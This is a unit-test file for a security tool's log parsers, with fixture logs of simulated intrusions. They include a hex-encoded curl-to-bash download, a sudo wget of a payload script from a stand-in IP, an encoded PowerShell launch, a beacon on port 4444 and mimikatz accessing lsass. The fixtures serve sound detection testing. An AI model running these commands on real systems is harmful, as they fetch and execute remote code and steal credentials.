import unittest

from liquidsecure.ingest import (
    parse_auditd,
    parse_auth_log,
    parse_cdm_json_lines,
    parse_evtx_xml,
    parse_lanl_rows,
    parse_provenance_rows,
    parse_snort_alerts,
    parse_sysmon_xml,
)

AUDITD_SAMPLE = """
type=USER_LOGIN msg=audit(1705329003.100:41211): pid=61007 uid=0 auid=4294967295 msg='op=login acct="root" exe="/usr/sbin/sshd" addr=203.0.113.45 terminal=ssh res=failed'
type=SYSCALL msg=audit(1705329092.800:41243): syscall=59 success=yes comm="bash" exe="/usr/bin/bash"
type=EXECVE msg=audit(1705329092.800:41243): argc=3 a0="bash" a1="-c" a2=6375726C202D7320687474703A2F2F3230332E302E3131332E34352F782E7368207C2062617368
type=ADD_USER msg=audit(1705329137.800:41245): pid=62140 msg='op=adding user id=1001 exe="/usr/sbin/useradd" res=success'
not a log line
"""

AUTH_SAMPLE = """
Mar 15 02:00:01 web-01 sshd[3821]: Failed password for root from 198.51.100.26 port 54100 ssh2
Mar 15 02:15:00 web-01 sshd[4001]: Accepted password for backup from 198.51.100.12 port 61100 ssh2
Mar 15 02:15:07 web-01 sudo[4011]: backup : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://198.51.100.12/payload.sh
"""

SYSMON_SAMPLE = """
<Events>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID>1</EventID>
      <TimeCreated SystemTime="2024-01-15T14:30:01.000Z"/>
      <Computer>DESKTOP-VICTIM</Computer>
    </System>
    <EventData>
      <Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data>
      <Data Name="CommandLine">cmd.exe /c powershell -enc JABjAGwAaQBlAG4AdA==</Data>
      <Data Name="ParentImage">C:\\Windows\\explorer.exe</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID>3</EventID>
      <TimeCreated SystemTime="2024-01-15T14:30:30.000Z"/>
      <Computer>DESKTOP-VICTIM</Computer>
    </System>
    <EventData>
      <Data Name="Image">C:\\Temp\\beacon.exe</Data>
      <Data Name="DestinationIp">198.51.100.25</Data>
      <Data Name="DestinationPort">4444</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID>10</EventID>
      <TimeCreated SystemTime="2024-01-15T14:32:05.000Z"/>
      <Computer>DESKTOP-VICTIM</Computer>
    </System>
    <EventData>
      <Data Name="SourceImage">C:\\Temp\\mimikatz.exe</Data>
      <Data Name="TargetImage">C:\\Windows\\System32\\lsass.exe</Data>
      <Data Name="GrantedAccess">0x1FFFFF</Data>
    </EventData>
  </Event>
</Events>
"""

EVTX_SAMPLE = """
<Events>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID>4625</EventID>
      <TimeCreated SystemTime="2024-03-20T08:01:05.123456789Z"/>
      <Computer>DC01.contoso.com</Computer>
    </System>
    <EventData>
      <Data Name="TargetUserName">administrator</Data>
      <Data Name="IpAddress">10.0.5.23</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID>4769</EventID>
      <TimeCreated SystemTime="2024-04-11T13:05:02.004113600Z"/>
      <Computer>DC01.contoso.local</Computer>
    </System>
    <EventData>
      <Data Name="TargetUserName">jsmith@CONTOSO.LOCAL</Data>
      <Data Name="ServiceName">FS01$</Data>
      <Data Name="TicketEncryptionType">0x17</Data>
    </EventData>
  </Event>
</Events>
"""

SNORT_SAMPLE = """
01/15-14:32:01.234567  [**] [1:2001219:19] ET SCAN Potential SSH Scan [**] [Classification: Attempted Information Leak] [Priority: 2] {TCP} 198.51.100.25:54321 -> 10.0.0.50:22
01/15-14:32:10.000000  [**] [1:2006446:15] ET WEB_SERVER Possible SQL Injection Attempt UNION SELECT in HTTP URI [**] [Priority: 1] {TCP} 198.51.100.25:55555 -> 10.0.0.50:80
"""

CDM_SAMPLE = """
{"datum":{"com.bbn.tc.schema.avro.cdm18.Subject":{"uuid":"S1","properties":{"path":{"string":"/bin/bash"}}}},"CDMVersion":"18","source":"SOURCE_LINUX"}
{"datum":{"com.bbn.tc.schema.avro.cdm18.FileObject":{"uuid":"F1","baseObject":{"properties":{"path":{"string":"/etc/passwd"}}}}},"CDMVersion":"18","source":"SOURCE_LINUX"}
{"datum":{"com.bbn.tc.schema.avro.cdm18.Event":{"uuid":"E1","type":"EVENT_READ","subject":{"com.bbn.tc.schema.avro.cdm18.UUID":"S1"},"predicateObject":{"com.bbn.tc.schema.avro.cdm18.UUID":"F1"},"timestampNanos":1522706861813350340}},"CDMVersion":"18","source":"SOURCE_LINUX"}
not-json
"""


class IngestTests(unittest.TestCase):
    def test_auditd(self):
        events = parse_auditd(AUDITD_SAMPLE, default_host="web-01")
        self.assertEqual(len(events), 4)
        self.assertEqual(events[0].action, "auth_failed")
        self.assertEqual(events[0].subject, "user:root")
        self.assertEqual(events[2].action, "exec_suspicious")
        self.assertEqual(events[2].subject, "proc:bash")
        self.assertEqual(events[3].action, "create_user")

    def test_auth_log(self):
        events = parse_auth_log(AUTH_SAMPLE)
        self.assertEqual(len(events), 3)
        self.assertEqual(events[0].action, "auth_failed")
        self.assertEqual(events[0].host, "web-01")
        self.assertEqual(events[1].action, "auth_success")
        self.assertEqual(events[2].action, "sudo_exec_suspicious")

    def test_sysmon(self):
        events = parse_sysmon_xml(SYSMON_SAMPLE)
        self.assertEqual(len(events), 3)
        self.assertEqual(events[0].action, "exec_suspicious")
        self.assertEqual(events[0].host, "desktop-victim")
        self.assertEqual(events[1].action, "connect")
        self.assertEqual(events[1].obj, "net:198.51.100.25:4444")
        self.assertEqual(events[2].action, "access_process_sensitive")

    def test_evtx(self):
        events = parse_evtx_xml(EVTX_SAMPLE)
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0].action, "auth_failed")
        self.assertEqual(events[0].host, "dc01")
        self.assertEqual(events[1].action, "kerberos_weak_ticket")

    def test_snort(self):
        alerts = parse_snort_alerts(SNORT_SAMPLE)
        self.assertEqual(len(alerts), 2)
        self.assertEqual(alerts[0].stage, "Recon")
        self.assertEqual(alerts[0].host, "10.0.0.50")
        self.assertEqual(alerts[1].stage, "InitialAccess")
        self.assertGreater(alerts[1].severity, alerts[0].severity)

    def test_lanl_rows(self):
        events = parse_lanl_rows(
            [
                {
                    "src_node": "C17693",
                    "dst_node": "C305",
                    "operation": "LogOn",
                    "timestamp_rec": 1420243351000000000,
                    "label": 1,
                    "success": "Success",
                    "logon_type": "Network",
                    "auth_type": "NTLM",
                }
            ]
        )
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event.host, "C17693")
        self.assertEqual(event.subject, "proc:logon")
        self.assertEqual(event.obj, "host:C305")
        self.assertEqual(event.action, "logon_network_ntlm_success")
        self.assertEqual(event.label, "malicious")

    def test_cdm_json_lines(self):
        events = parse_cdm_json_lines(CDM_SAMPLE)
        self.assertEqual(len(events), 1)
        event = events[0]
        self.assertEqual(event.subject, "proc:bash")
        self.assertEqual(event.action, "read")
        self.assertEqual(event.obj, "file:passwd")
        self.assertEqual(event.sensor, "edr")

    def test_provenance_rows(self):
        rows = [
            {"src_node": "a" * 64, "dst_node": "b" * 64, "operation": "EVENT_CONNECT", "timestamp_rec": 1522706861813350340, "event_uuid": "E1"},
            {"src_node": "a" * 64, "dst_node": "c" * 64, "operation": "EVENT_READ", "timestamp_rec": 1522706861813350340, "event_uuid": "E2"},
        ]
        events = parse_provenance_rows(rows)
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0].action, "connect")
        self.assertEqual(events[0].sensor, "net")
        self.assertEqual(events[1].sensor, "edr")

    def test_malformed_inputs_return_empty(self):
        self.assertEqual(parse_auditd("junk"), [])
        self.assertEqual(parse_sysmon_xml("<not-xml"), [])
        self.assertEqual(parse_evtx_xml(""), [])
        self.assertEqual(parse_snort_alerts("junk"), [])
        self.assertEqual(parse_cdm_json_lines("junk"), [])


if __name__ == "__main__":
    unittest.main()
